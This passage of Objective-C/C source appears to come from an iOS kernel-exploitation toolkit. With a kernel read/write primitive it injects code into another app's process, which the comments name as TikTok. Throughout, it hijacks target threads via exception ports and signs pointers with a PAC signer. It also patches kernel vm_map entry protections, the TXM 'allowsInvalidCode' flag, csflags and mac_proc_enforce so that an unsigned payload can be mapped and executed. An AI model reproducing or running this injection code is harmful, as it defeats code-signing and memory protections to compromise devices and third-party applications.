        (void)RCDuoResolveRemoteSymbol("mach_task_self_", &taskSelfSym, NULL);
        (void)RCDuoResolveRemoteSymbol("open", &openFn, NULL);
        (void)RCDuoResolveRemoteSymbol("fcntl", &fcntlFn, NULL);
        uint32_t sigOff = 0, sigSize = 0;
        if (payloadSize >= 32) {
            uint32_t ncmds = 0;
            memcpy(&ncmds, payload + 16, 4);
            size_t pos = 32;
            for (uint32_t i = 0; i < ncmds && pos + 8 <= payloadSize; ++i) {
                uint32_t cmd = 0, cmdsize = 0;
                memcpy(&cmd, payload + pos, 4);
                memcpy(&cmdsize, payload + pos + 4, 4);
                if (cmd == 0x1d && pos + 16 <= payloadSize) {
                    memcpy(&sigOff, payload + pos + 8, 4);
                    memcpy(&sigSize, payload + pos + 12, 4);
                    break;
                }
                if (!cmdsize) break;
                pos += cmdsize;
            }
        }
        uint64_t taskPort = 0;
        if (taskSelfSym) {
            uint8_t pb[4] = {0};
            if (RCDuoReadTargetMemoryViaAperture(targetProc,
                    taskSelfSym, pb, 4, logger, NULL))
                memcpy(&taskPort, pb, 4);
        }
        RCLog(logger,
              @"RC DUO INJECT file_probe step=prep remap=0x%016llx open=0x%016llx fcntl=0x%016llx sig_off=0x%x sig_size=0x%x task=0x%x",
              (unsigned long long)remapFn, (unsigned long long)openFn,
              (unsigned long long)fcntlFn, sigOff, sigSize, taskPort);
        if (remapFn && openFn && fcntlFn && taskPort && sigOff && sigSize &&
            mmapFn) {
            /* fsignatures: file_start(0), blob_start(sigOff), blob_size, 0 */
            uint64_t siginfo[4] = { 0, (uint64_t)sigOff, (uint64_t)sigSize, 0 };
            /* First try F_ADDFILESIGS_RETURN locally in Demo (same file vnode);
             * if it succeeds the vnode gets its cs_blob globally and TikTok's
             * later Mach VM remap can associate it with TXM even if TikTok's own
             * fcntl is blocked. */
            struct { int64_t file_start; uint64_t blob_start; uint64_t blob_size; uint64_t fs_size; } lfs = { 0, (uint64_t)sigOff, (uint64_t)sigSize, 0 };
            int lfd = open(pathBuf, O_RDONLY);
            int lret = -1, lerr = 0;
            if (lfd >= 0) {
                errno = 0;
                lret = fcntl(lfd, 97 /* F_ADDFILESIGS_RETURN */, &lfs);
                lerr = errno;
            }
            RCLog(logger,
                  @"RC DUO INJECT file_probe step=local_fcntl fd=%d ret=%d errno=%d end_off=0x%llx",
                  lfd, lret, lerr, (unsigned long long)lfs.file_start);
            if (lfd >= 0) close(lfd);
            BOOL spillOK = RCDuoRemoteSpill(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                scratch + 0x340, (const uint8_t *)siginfo, 32, setjmpFn,
                logger, &operationError);
            uint64_t fdRet = ~0ULL;
            BOOL openOK = spillOK && RCDuoRemoteDispatch(signer, targetThread,
                targetOriginalOptions, exceptionPort, pending, pendingActive,
                openFn, (uint64_t[]){ pathBuffer, 0, 0 }, 3, NULL, 0,
                &fdRet, logger, &operationError, @"file-probe-open");
            int32_t fd = (int32_t)(uint32_t)fdRet;
            uint64_t fcntlRet = 0;
            BOOL fcntlDispOK = openOK && fd >= 0;
            if (lret != 0) {
                fcntlRet = ~0ULL;
                fcntlDispOK = openOK && fd >= 0 && RCDuoRemoteDispatch(signer,
                    targetThread, targetOriginalOptions, exceptionPort,
                    pending, pendingActive, fcntlFn,
                    (uint64_t[]){ (uint64_t)(uint32_t)fd,
                        97 /* F_ADDFILESIGS_RETURN */,
                        scratch + 0x340, 0 }, 3, NULL, 0, &fcntlRet, logger,
                    &operationError, @"file-probe-addfilesigs");
            }
            uint32_t remoteErrno = 0;
            if (fcntlDispOK && fcntlRet == ~0ULL && errnoFn) {
                uint64_t errnoPtr = 0;
                if (RCDuoCallRemote(signer, targetThread,
                        targetOriginalOptions, exceptionPort, pending,
                        pendingActive, errnoFn, 0, 0, 0, 0, &errnoPtr,
                        logger, &operationError, @"file-probe-errno") &&
                    errnoPtr) {
                    uint8_t eb[4] = {0};
                    if (RCDuoReadTargetMemoryViaAperture(targetProc,
                            errnoPtr & kDuoUserVAMask, eb, 4, logger, NULL))
                        memcpy(&remoteErrno, eb, 4);
                }
            }
            BOOL fcntlOK = fcntlDispOK && fcntlRet == 0;
            RCLog(logger,
                  @"RC DUO INJECT file_probe step=open_fcntl open_ok=%d fd=%d fcntl_ok=%d ret=0x%llx errno=%u local_attached=%d",
                  openOK, fd, fcntlOK, (unsigned long long)fcntlRet,
                  remoteErrno, (lret == 0) ? 1 : 0);
            /* Proceed even if TikTok's fcntl failed, provided the local Demo
             * fcntl attached the cs_blob (or TikTok's own succeeded). */
            if (lret != 0 && !fcntlOK) {
                RCLog(logger, @"RC DUO INJECT file_probe step=no_cs_blob");
            }
            uint64_t fileMap = 0;
            BOOL haveBlob = (lret == 0) || fcntlOK;
            BOOL mapOK = NO;
            uint64_t vmMap = 0, targetTask2 = 0;
            if (haveBlob) {
                uint64_t probeRawRo = 0, probeRawTask = 0;
                if (RCRead64(targetProc + o->proc_ro, &probeRawRo,
                             NULL, @"probe target proc_ro") &&
                    RCRead64(RCPointerForAccess(probeRawRo) + 0x8,
                             &probeRawTask, NULL,
                             @"probe target pr_task")) {
                    targetTask2 = RCPointerForAccess(probeRawTask);
                }
                if (!RCIsKernelPointer(targetTask2) ||
                    !RCReadPointer(targetTask2 + o->task_map, &vmMap,
                                   &operationError, @"probe vm_map")) {
                    vmMap = 0;
                }
            }
            if (vmMap) {
                /* iOS 27 vm_map layout (verified by lara-f2 docs):
                 * +0x00 first entry, +0x08 last entry (links.prev),
                 * +0x10 min, +0x18 max, +0x28 nentries, +0x58 pmap.
                 * Place our file mapping with MAP_FIXED just above the last
                 * entry so the last entry becomes ours; no RB tree needed. */
                uint64_t lastRaw = 0, lastPtr = 0, lastStart = 0, lastEnd = 0;
                if (RCRead64(vmMap + 0x08, &lastRaw, NULL,
                             @"probe last entry") ) {
                    lastPtr = RCDuoSafeKernelPointer(lastRaw);
                }
                if (lastPtr) {
                    RCRead64(lastPtr + 0x10, &lastStart, NULL,
                             @"probe last start");
                    RCRead64(lastPtr + 0x18, &lastEnd, NULL,
                             @"probe last end");
                }
                RCLog(logger,
                      @"RC DUO INJECT file_probe step=last_entry vm=0x%016llx ptr=0x%016llx start=0x%016llx end=0x%016llx",
                      (unsigned long long)vmMap,
                      (unsigned long long)lastPtr,
                      (unsigned long long)lastStart,
                      (unsigned long long)lastEnd);
                uint64_t fixedTarget = 0;
                const uint64_t mapEndLimit = UINT64_C(0x8000000000);
                if (lastEnd > lastStart && lastEnd < mapEndLimit) {
                    uint64_t t = (lastEnd + UINT64_C(0x3fff)) &
                        ~UINT64_C(0x3fff);
                    if (t == lastEnd) t += UINT64_C(0x4000);
                    if (t + UINT64_C(0x34000) <= mapEndLimit)
                        fixedTarget = t;
                }
                if (!fixedTarget) {
                    fixedTarget = (mapEndLimit - UINT64_C(0x400000)) &
                        ~UINT64_C(0x3fff);
                }
                RCLog(logger,
                      @"RC DUO INJECT file_probe step=mmap_target target=0x%016llx",
                      (unsigned long long)fixedTarget);
                uint64_t mapArgs[6] = { fixedTarget, 0x34000, 3 /* R|W */,
                    0x12 /* MAP_PRIVATE|MAP_FIXED */,
                    (uint64_t)(uint32_t)fd, 0 };
                mapOK = RCDuoRemoteDispatch(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, mmapFn, mapArgs, 6, NULL, 0, &fileMap,
                    logger, &operationError, @"file-probe-mmap-fixed");
                fileMap &= kDuoUserVAMask;
                RCLog(logger,
                      @"RC DUO INJECT file_probe step=mmap_fixed ok=%d base=0x%016llx target=0x%016llx",
                      mapOK, (unsigned long long)fileMap,
                      (unsigned long long)fixedTarget);
            }
            if (mapOK && fileMap && vmMap) {
                uint64_t newLastRaw = 0, newLast = 0, newStart = 0, newEnd = 0;
                if (RCRead64(vmMap + 0x08, &newLastRaw, NULL,
                             @"probe new last")) {
                    newLast = RCDuoSafeKernelPointer(newLastRaw);
                }
                if (newLast) {
                    RCRead64(newLast + 0x10, &newStart, NULL,
                             @"probe new entry start");
                    RCRead64(newLast + 0x18, &newEnd, NULL,
                             @"probe new entry end");
                }
                RCLog(logger,
                      @"RC DUO INJECT file_probe step=link_cand off=0x8 entry=0x%016llx start=0x%016llx end=0x%016llx",
                      (unsigned long long)newLast,
                      (unsigned long long)newStart,
                      (unsigned long long)newEnd);
                uint64_t entry = 0;
                if (newLast && fileMap >= newStart && fileMap < newEnd) {
                    entry = newLast;
                    RCLog(logger,
                          @"RC DUO INJECT file_probe step=vm_entry_hit layout=4 entry=0x%016llx start=0x%016llx end=0x%016llx",
                          (unsigned long long)entry,
                          (unsigned long long)newStart,
                          (unsigned long long)newEnd);
                }
                if (entry) {
                    uint64_t fq = 0;
                    RCRead64(entry + 0x38, &fq, NULL, @"probe flags38");
                    uint32_t fl = (uint32_t)fq;
                    uint32_t prot = (fl >> 4) & 7;
                    uint32_t maxp = (fl >> 8) & 0xf;
                    RCLog(logger,
                          @"RC DUO INJECT file_probe step=flags_probe off=0x38 value=0x%016llx prot=%u max=%u",
                          (unsigned long long)fq, prot, maxp);
                    uint32_t newFl = (fl & ~((uint32_t)0xf << 8)) |
                        ((uint32_t)7 << 8);
                    uint64_t newQ = (fq & ~(uint64_t)0xffffffffULL) |
                        (uint64_t)newFl;
                    RCLog(logger,
                          @"RC DUO INJECT file_probe step=entry_flags off=0x38 old=0x%08x new=0x%08x prot=%u max=%u",
                          fl, newFl, (fl >> 4) & 7, (fl >> 8) & 0xf);
                    uint64_t rb = 0;
                    if (RCWrite64(entry + 0x38, newQ, NULL,
                                  @"probe entry max patch") &&
                        RCRead64(entry + 0x38, &rb, NULL,
                                 @"probe entry flags readback") &&
                        (uint32_t)rb == newFl) {
                        RCLog(logger,
                              @"RC DUO INJECT file_probe step=entry_flags_readback ok=1 value=0x%016llx",
                              (unsigned long long)rb);
                        uint64_t mprotRet = ~0ULL;
                        BOOL mprotDispOK = machVmProtectFn &&
                            RCDuoRemoteDispatch(signer, targetThread,
                                targetOriginalOptions, exceptionPort, pending,
                                pendingActive, machVmProtectFn,
                                (uint64_t[]){ taskPort, fileMap, 0x34000,
                                    0, 5 }, 5, NULL, 0, &mprotRet, logger,
                                &operationError,
                                @"file-probe-mach-vm-protect-rx");
                        RCLog(logger,
                              @"RC DUO INJECT file_probe step=mach_vm_protect_rx disp=%d kr=0x%llx",
                              mprotDispOK, (unsigned long long)mprotRet);
                        uint64_t postFq = 0;
                        BOOL havePost = RCRead64(entry + 0x38, &postFq, NULL,
                                                 @"probe entry flags post");
                        uint32_t pf = (uint32_t)postFq;
                        uint32_t postProt = (pf >> 4) & 7;
                        uint32_t postMax = (pf >> 8) & 0xf;
                        if (havePost) {
                            RCLog(logger,
                                  @"RC DUO INJECT file_probe step=entry_flags_post off=0x38 value=0x%08x prot=%u max=%u",
                                  pf, postProt, postMax);
                        }
                        BOOL txmExecOK = havePost && mprotDispOK &&
                            mprotRet == 0 && (postProt & 4) != 0;

                        if (!txmExecOK) {
                            RCLog(logger,
                                  @"RC DUO INJECT file_probe step=txm_rejected prot=%u max=%u",
                                  postProt, postMax);
                            /* Locate pmap->txm_addr_space (pmap+0x88, PAC-signed)
                             * and set TXMAddressSpace_t.allowsInvalidCode
                             * (byte at +0x30, bit0) to 1, then retry protect. */
                            uint64_t pmapRaw = 0, pmap = 0;
                            if (RCRead64(vmMap + 0x58, &pmapRaw, NULL,
                                         @"probe pmap")) {
                                pmap = RCDuoSafeKernelPointer(pmapRaw);
                            }
                            RCLog(logger,
                                  @"RC DUO INJECT file_probe step=txm_pmap raw=0x%016llx pmap=0x%016llx",
                                  (unsigned long long)pmapRaw,
                                  (unsigned long long)pmap);
                            uint64_t txmRaw = 0, txm = 0;
                            if (pmap && RCRead64(pmap + 0x88, &txmRaw, NULL,
                                                 @"probe txm ptr")) {
                                txm = RCDuoSafeKernelPointer(txmRaw);
                            }
                            RCLog(logger,
                                  @"RC DUO INJECT file_probe step=txm_space raw=0x%016llx txm=0x%016llx",
                                  (unsigned long long)txmRaw,
                                  (unsigned long long)txm);
                            uint64_t tv = 0;
                            if (txm && RCRead64(txm + 0x30, &tv, NULL,
                                                @"probe txm allows")) {
                                RCLog(logger,
                                      @"RC DUO INJECT file_probe step=txm_allows off=0x30 value=0x%016llx byte=0x%02x",
                                      (unsigned long long)tv,
                                      (unsigned)(tv & 0xff));
                                uint64_t nv = (tv & ~(uint64_t)0xff) |
                                    ((tv & 0xff) | 1ULL);
                                BOOL wrote = RCWrite64(txm + 0x30, nv, NULL,
                                    @"probe txm allows write");
                                uint64_t vr = 0;
                                BOOL readOK = RCRead64(txm + 0x30, &vr, NULL,
                                    @"probe txm allows readback");
                                RCLog(logger,
                                      @"RC DUO INJECT file_probe step=txm_allows_write ok=%d read=%d value=0x%016llx",
                                      wrote, readOK,
                                      (unsigned long long)vr);
                                if (wrote && readOK && (vr & 1ULL)) {
                                    uint64_t rb2 = 0;
                                    BOOL repatchOK = RCWrite64(entry + 0x38,
                                        newQ, NULL,
                                        @"probe entry max repatch") &&
                                        RCRead64(entry + 0x38, &rb2, NULL,
                                                 @"probe repatch readback");
                                    RCLog(logger,
                                          @"RC DUO INJECT file_probe step=entry_repatch ok=%d value=0x%016llx",
                                          repatchOK,
                                          (unsigned long long)rb2);
                                    if (repatchOK &&
                                        (uint32_t)rb2 == newFl) {
                                        uint64_t kr2 = ~0ULL;
                                        BOOL d2 = machVmProtectFn &&
                                            RCDuoRemoteDispatch(signer,
                                                targetThread,
                                                targetOriginalOptions,
                                                exceptionPort, pending,
                                                pendingActive, machVmProtectFn,
                                                (uint64_t[]){ taskPort, fileMap,
                                                    0x34000, 0, 5 }, 5,
                                                NULL, 0, &kr2, logger,
                                                &operationError,
                                                @"file-probe-mach-vm-protect-rx2");
                                        RCLog(logger,
                                              @"RC DUO INJECT file_probe step=mach_vm_protect_rx2 disp=%d kr=0x%llx",
                                              d2, (unsigned long long)kr2);
                                        uint64_t p2 = 0;
                                        BOOL h2 = RCRead64(entry + 0x38, &p2,
                                                          NULL,
                                                          @"probe post2");
                                        if (h2) {
                                            uint32_t f2 = (uint32_t)p2;
                                            RCLog(logger,
                                                  @"RC DUO INJECT file_probe step=entry_flags_post2 value=0x%08x prot=%u max=%u",
                                                  f2, (f2 >> 4) & 7,
                                                  (f2 >> 8) & 0xf);
                                            txmExecOK = d2 && kr2 == 0 &&
                                                (((f2 >> 4) & 7) & 4) != 0;
                                            if (txmExecOK) {
                                                mprotDispOK = d2;
                                                mprotRet = kr2;
                                            }
                                        }
                                        if (!txmExecOK) {
                                            uint64_t rb3 = 0;
                                            BOOL rep3 = RCWrite64(entry + 0x38,
                                                newQ, NULL,
                                                @"probe entry max repatch2") &&
                                                RCRead64(entry + 0x38, &rb3,
                                                         NULL,
                                                         @"probe repatch2 read");
                                            RCLog(logger,
                                                  @"RC DUO INJECT file_probe step=entry_repatch2 ok=%d value=0x%016llx",
                                                  rep3,
                                                  (unsigned long long)rb3);
                                            uint64_t kr3 = ~0ULL;
                                            BOOL d3 = rep3 && (uint32_t)rb3 == newFl &&
                                                machVmProtectFn &&
                                                RCDuoRemoteDispatch(signer,
                                                    targetThread,
                                                    targetOriginalOptions,
                                                    exceptionPort, pending,
                                                    pendingActive,
                                                    machVmProtectFn,
                                                    (uint64_t[]){ taskPort,
                                                        fileMap, 0x34000, 0,
                                                        0x10 | 5 }, 5, NULL, 0,
                                                    &kr3, logger,
                                                    &operationError,
                                                    @"file-probe-mach-vm-protect-copy");
                                            RCLog(logger,
                                                  @"RC DUO INJECT file_probe step=mach_vm_protect_copy disp=%d kr=0x%llx",
                                                  d3, (unsigned long long)kr3);
                                            uint64_t curRaw = 0, curEnt = 0;
                                            uint64_t curFq = 0;
                                            if (RCRead64(vmMap + 0x08,
                                                         &curRaw, NULL,
                                                         @"probe copy last")) {
                                                curEnt = RCDuoSafeKernelPointer(curRaw);
                                            }
                                            if (curEnt) {
                                                entry = curEnt;
                                            }
                                            BOOL h3 = RCRead64(entry + 0x38,
                                                &curFq, NULL,
                                                @"probe post3");
                                            if (h3) {
                                                uint32_t f3 = (uint32_t)curFq;
                                                RCLog(logger,
                                                      @"RC DUO INJECT file_probe step=entry_flags_post3 entry=0x%016llx value=0x%08x prot=%u max=%u",
                                                      (unsigned long long)entry,
                                                      f3, (f3 >> 4) & 7,
                                                      (f3 >> 8) & 0xf);
                                                txmExecOK = d3 && kr3 == 0 &&
                                                    (((f3 >> 4) & 7) & 4) != 0;
                                                if (txmExecOK) {
                                                    mprotDispOK = d3;
                                                    mprotRet = kr3;
                                                }
                                            }
                                        }
                                    }
                                }
                            }
                        }
                        if (txmExecOK && mprotDispOK && mprotRet == 0) {
                            uint64_t callArgs[4] = { 0x1234, 0, 0, 0 };
                            uint64_t shellRet = 0;
                            fileExecOK = RCDuoRemoteDispatchArgs(signer,
                                targetThread, targetOriginalOptions,
                                exceptionPort, pending, pendingActive,
                                fileMap + 0x4120, callArgs, 4, NULL, 0, YES, 0,
                                &shellRet, logger, &operationError,
                                @"file-probe-exec-mprot");
                            RCLog(logger,
                                  @"RC DUO INJECT file_probe exec_mprot ok=%d ret=0x%llx expected=0x1234",
                                  fileExecOK, (unsigned long long)shellRet);
                        } else {
                            RCLog(logger,
                                  @"RC DUO INJECT file_probe step=exec_skipped reason=txm-no-exec prot=%u max=%u",
                                  postProt, postMax);
                        }
                    } else {
                        RCLog(logger,
                              @"RC DUO INJECT file_probe step=entry_flags_write_failed=1");
                    }
                }
            }
        }
        operationError = nil;
    }
    if (!fileExecOK) {
        operationError = RCError(290,
            @"signed file RX remap probe did not execute");
        goto cleanup;
    }
    RCLog(logger, @"RC DUO INJECT exec_probe=PASS target_pid=%d", targetPID);
    success = YES;
    goto cleanup;
    BOOL dlopenCallOK = RCDuoCallRemote(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            dlopenFn, pathBuffer, 2, 0, 0, &handle, logger,
            &operationError, @"local-dlopen");
    if (!dlopenCallOK) goto cleanup;
    uint64_t canonicalHandle = handle & kDuoUserVAMask;
    if (!handle || !canonicalHandle) {
        RCDuoLogRemoteDlerror(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, dlerrorFn, strlenFn,
            targetProc, logger, @"orig");
        operationError = RCError(268, [NSString stringWithFormat:
            @"target dlopen returned null handle=0x%016llx", handle]);
        goto cleanup;
    }
    RCLog(logger,
          @"RC DUO INJECT dlopen=PASS handle=0x%016llx target_pid=%d path=%s",
          handle, targetPID, pathBuf);
    success = YES;
cleanup:
    if (macEnforceCleared) {
        NSError *enforceCleanupError = nil;
        if (RCWrite64(macEnforceSlot, macEnforceOriginal,
                      &enforceCleanupError,
                      @"cleanup mac_proc_enforce restore")) {
            macEnforceCleared = NO;
            RCLog(logger, @"RC DUO INJECT cleanup_enforce_restored=1");
        } else {
            RCLog(logger, @"RC DUO INJECT cleanup_enforce_restore_failed=1");
            if (!operationError) operationError = enforceCleanupError;
        }
    }
    if (csflagsPatched) {
        NSError *restoreError = nil;
        BOOL restored = csflagsAlias &&
            RCWrite64(csflagsAlias, originalQword, &restoreError,
                      @"local csflags restore");
        if (restored &&
            RCQuiesceTransport(180000, logger, &restoreError,
                               @"local-csflags-restore")) {
            csflagsPatched = NO;
            RCLog(logger,
                  @"RC DUO INJECT csflags_restored address=0x%016llx value=0x%016llx target_pid=%d",
                  ro + 0x20, originalQword, targetPID);
        } else {
            RCLog(logger,
                  @"RC DUO INJECT csflags_restore_failed=1 address=0x%016llx original=0x%016llx target_pid=%d reboot_required=1",
                  ro + 0x20, originalQword, targetPID);
            if (!operationError) operationError = restoreError ?:
                RCError(269, @"target csflags restore failed");
            success = NO;
        }
    }
    if (!success) {
        NSError *reportedError = operationError ?:
            RCError(270, @"local dylib injection failed");
        if (error) *error = reportedError;
        RCLog(logger, @"RC DUO INJECT FAIL target_pid=%d error=%@",
              targetPID, reportedError.localizedDescription ?: @"unknown");
    }
    if (patchedPayload) {
        free(patchedPayload);
        patchedPayload = NULL;
    }
    (void)callResult;
    return success;
}

typedef BOOL (^RCDuoRemoteBody)(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t targetProc, pid_t targetPID, krw_log_block_t logger,
    NSError **error);


static BOOL RCDuoResolveSyntheticThread(
    uint64_t targetTask, mach_port_t port,
    uint64_t *threadOut, uint64_t *troOut, uint32_t *ctidOut,
    uint64_t *optionsOut, uint64_t *flagsOut,
    uint64_t *astWordAddrOut, uint64_t *astWordOut,
    uint64_t *machInfoAddrOut, uint64_t *machInfoOut,
    uint64_t *codeAddrOut, uint64_t *codeOut,
    krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    BOOL ok = NO, sessionOpen = NO;
    if (!RCReadSessionBegin(error, @"synth thread resolve")) goto out;
    sessionOpen = YES;
    uint64_t thread = 0, tro = 0, astAddr = 0, miAddr = 0, cdAddr = 0;
    uint32_t ctid = 0;
    if (!RCResolvePortKobject(targetTask, port, &thread, error) ||
        !RCReadPointer(thread + o->thread_t_tro, &tro, error,
                       @"synth thread_ro") ||
        !RCRead32(thread + o->thread_ctid, &ctid, error,
                  @"synth thread ctid") ||
        !RCRead64(thread + o->thread_options, optionsOut, error,
                  @"synth thread options") ||
        !RCRead64(thread + o->thread_machine_flags, flagsOut, error,
                  @"synth thread machine flags")) {
        goto out;
    }
    astAddr = thread + (o->thread_ast & ~7U);
    miAddr = thread + o->thread_mach_exc_os_reason;
    cdAddr = thread + o->thread_mach_exc_code;
    if (!RCRead64(astAddr, astWordOut, error, @"synth thread ast") ||
        !RCRead64(miAddr, machInfoOut, error, @"synth mach info") ||
        !RCRead64(cdAddr, codeOut, error, @"synth except code")) {
        goto out;
    }
    *threadOut = thread;
    *troOut = tro;
    *ctidOut = ctid;
    *astWordAddrOut = astAddr;
    *machInfoAddrOut = miAddr;
    *codeAddrOut = cdAddr;
    RCLog(logger,
          @"RC DUO SYNTH resolved thread=0x%016llx tro=0x%016llx ctid=0x%x opts=0x%016llx flags=0x%016llx",
          (unsigned long long)thread, (unsigned long long)tro, ctid,
          (unsigned long long)*optionsOut,
          (unsigned long long)*flagsOut);
    ok = YES;
out:
    if (sessionOpen) {
        NSError *endError = nil;
        if (!RCReadSessionEnd(&endError, @"synth thread resolve")) {
            if (ok && error) *error = endError;
            ok = NO;
        }
    }
    return ok;
}

static BOOL RCDuoResumeSyntheticAndCollect(
    uint64_t origThread, uint64_t origOptions,
    mach_port_t exceptionPort, RCDuoExceptionMessage *origPending,
    uint64_t resumeTarget, uint32_t synthPort, uint64_t guardCode,
    RCDuoExceptionMessage *synthOut, RCDuoExceptionMessage *origOut,
    krw_log_block_t logger, NSError **error) {
    RCDuoThreadState st = origPending->state;
    BOOL noPtrauth = (st.flags & RCArmThreadState64NoPtrauth) != 0;
    if (!noPtrauth) {
        if (error) *error = RCError(172,
            @"original thread lost no-ptrauth state before synthetic resume");
        return NO;
    }
    st.flags &= ~(RCArmThreadState64IBSignedLR |
                  RCArmThreadState64KernelSignedPC |
                  RCArmThreadState64KernelSignedLR);
    memset(st.x, 0, 8 * sizeof(st.x[0]));
    st.pc = resumeTarget;
    st.lr = UINT64_C(0x401);
    st.x[0] = synthPort;
    if (!RCPrepareCrossProcessExceptionReply(
            origThread, origOptions, @"synth-resume", logger, error)) {
        return NO;
    }
    RCLog(logger,
          @"RC DUO SYNTH dispatch thread_resume port=0x%x pc=0x%016llx",
          synthPort, (unsigned long long)resumeTarget);
    if (!RCReplyException(origPending, &st, error,
                          @"synthetic resume dispatch")) {
        return NO;
    }
    BOOL gotSynth = NO, gotOrig = NO;
    for (unsigned slice = 0; slice < 100 && !(gotSynth && gotOrig); ++slice) {
        RCDuoExceptionMessage msg = {0};
        if (!RCWaitException(exceptionPort, &msg, 200, NULL, @"")) continue;
        if (msg.exception == EXC_GUARD && !gotSynth &&
            RCExceptionIsInjectedGuard(&msg, guardCode)) {
            *synthOut = msg;
            gotSynth = YES;
            RCLog(logger,
                  @"RC DUO SYNTH guard trap pc=0x%016llx sp=0x%016llx flags=0x%x",
                  (unsigned long long)msg.state.pc,
                  (unsigned long long)msg.state.sp, msg.state.flags);
        } else if (msg.exception == EXC_BAD_ACCESS &&
                   msg.codeCount >= 2 &&
                   msg.code[1] == UINT64_C(0x401) && !gotOrig) {
            *origOut = msg;
            gotOrig = YES;
            RCLog(logger,
                  @"RC DUO SYNTH original return fault pc=0x%016llx",
                  (unsigned long long)msg.state.pc);
        } else {
            RCLog(logger,
                  @"RC DUO SYNTH unexpected message exception=%u code0=0x%016llx code1=0x%016llx pc=0x%016llx",
                  msg.exception,
                  msg.codeCount ? (unsigned long long)msg.code[0] : 0,
                  msg.codeCount >= 2 ? (unsigned long long)msg.code[1] : 0,
                  (unsigned long long)msg.state.pc);
            if (error && !*error) *error = RCError(173,
                @"unexpected exception during synthetic resume");
            return NO;
        }
    }
    if (!gotSynth || !gotOrig) {
        if (error && !*error) *error = RCError(173,
            [NSString stringWithFormat:
             @"synthetic resume incomplete got_synth=%d got_orig=%d",
             gotSynth, gotOrig]);
        return NO;
    }
    return YES;
}

static BOOL RCRunDuoRemoteCall(BOOL runOverlay,
                               const char *targetName,
                               pid_t targetPIDOverride,
                               RCDuoRemoteBody remoteBody,
                               void (^progress)(NSInteger),
                               pid_t *remotePID, krw_log_block_t logger,
                               NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported()) {
        if (error) *error = RCError(1,
            @"RemoteCall milestone requires an exact supported x1 build");
        return NO;
    }
    // An arm64 slice can execute PACIA as a no-op on this device. Reject it
    // before touching the target, even if a future carrier clears the gate.
    if (!krw_duo_pac_self_test(NULL, error)) return NO;
    if (!krw_is_ready()) {
        if (error) *error = RCError(2, @"KRW is not initialized");
        return NO;
    }
    KRWInfo info = krw_info();
    // Run 49 proved the complete queued handoff with a foreground worker on
    // owned threads. The capability bit describes the controller's local
    // carrier and remains unset. Require the authenticated live worker here
    // so every read, write, and quiesce in this call uses that carrier.
    if (!gRCDuoWorkerIO || gRCDuoWorkerIO->fd < 0 ||
        gRCDuoWorkerIO->pendingScriptSequence ||
        gRCDuoWorkerIO->slide != info.kernelSlide ||
        gRCDuoWorkerIO->base != info.kernelBase) {
        if (error) *error = RCError(68,
            @"Duo RemoteCall requires an authenticated worker I/O session on this boot");
        return NO;
    }
    if (!(info.capabilities & KRWCapabilityArbitraryMappedRead) ||
        !(info.capabilities & KRWCapabilityArbitraryMappedWrite)) {
        if (error) *error = RCError(3, @"mapped kernel read/write unavailable");
        return NO;
    }

    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    NSError *operationError = nil;
    mach_port_t selfThreadMach = MACH_PORT_NULL;
    mach_port_t dummyThreadMach = MACH_PORT_NULL;
    mach_port_t exceptionPort = MACH_PORT_NULL;
    uint64_t selfProc = 0, selfTask = 0, selfThread = 0;
    uint64_t targetProc = 0, targetTask = 0, targetThread = 0, targetTro = 0;
    uint64_t targetListHead = 0, targetPrev = 0;
    uint32_t targetCtid = 0;
    uint32_t targetState = 0;
    const char *targetPick = "head-oldest";
    uint32_t selfSharedCacheSlide = 0, targetSharedCacheSlide = 0;
    uint64_t dummyThread = 0, dummyTro = 0;
    uint64_t targetRopKey = 0, targetJopKey = 0;
    uint64_t targetOriginalOptions = 0;
    uint64_t targetOriginalMachineFlagsWord = 0;
    uint64_t originalActionsPointer = 0;
    uint64_t originalGuardWord = 0;
    uint64_t originalMachInfo = 0, originalCode = 0, originalASTWord = 0;
    uint64_t guardWordAddress = 0, deliverGuardWord = 0;
    uint64_t machInfoAddress = 0, codeAddress = 0, astWordAddress = 0;
    uint64_t guardCode = 0, machInfo = RCOSReasonGuard;
    uint64_t astBit = 0, astWord = 0;
    BOOL actionsMayBeInstalled = NO;
    BOOL dummyMutexSafe = YES;
    BOOL guardPatched = NO, guardFieldsPatched = NO;
    BOOL injectionPatched = NO;
    BOOL readSessionOpen = NO, postWakeRestored = NO;
    BOOL firstExceptionReceived = NO, firstExceptionReplied = NO;
    BOOL returnExceptionReceived = NO, returnExceptionReplied = NO;
    BOOL targetParked = NO;
    BOOL postTargetQuiesced = NO;
    BOOL targetNoPtrauthEnabled = NO;
    BOOL syntheticActive = NO;
    uint64_t syntheticExitTarget = 0;
    RCDuoPACSigner pacSigner;
    RCInitializePACSigner(&pacSigner);
    RCDuoExceptionMessage firstException = {0};
    RCDuoExceptionMessage returnException = {0};
    BOOL success = NO;

    gRCProcFindLogger = logger;
    RCLog(logger, @"RC DUO BEGIN slide=0x%016llx", info.kernelSlide);
    if (runOverlay && progress) progress(0);
    char targetNameBuffer[33] = {0};
    RCTargetNameFromArguments(targetName, targetNameBuffer,
                              sizeof(targetNameBuffer));
    pid_t targetPID = targetPIDOverride > 1 ?
        targetPIDOverride : RCTargetPIDFromArguments();
    if (!RCReadSessionBegin(&operationError,
                            @"remote-call discovery")) goto cleanup;
    readSessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;
    if (targetPID > 1) {
        if (!RCResolveProcByPID(targetPID, info.kernelSlide,
                                &targetProc, &operationError)) goto cleanup;
    } else if (!RCResolveProcByName(targetNameBuffer, info.kernelSlide,
                                    &targetProc, &targetPID,
                                    &operationError)) {
        goto cleanup;
    }
    RCLog(logger, @"RC DUO RESOLVED target_name=%s target_pid=%d",
          targetNameBuffer, targetPID);
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
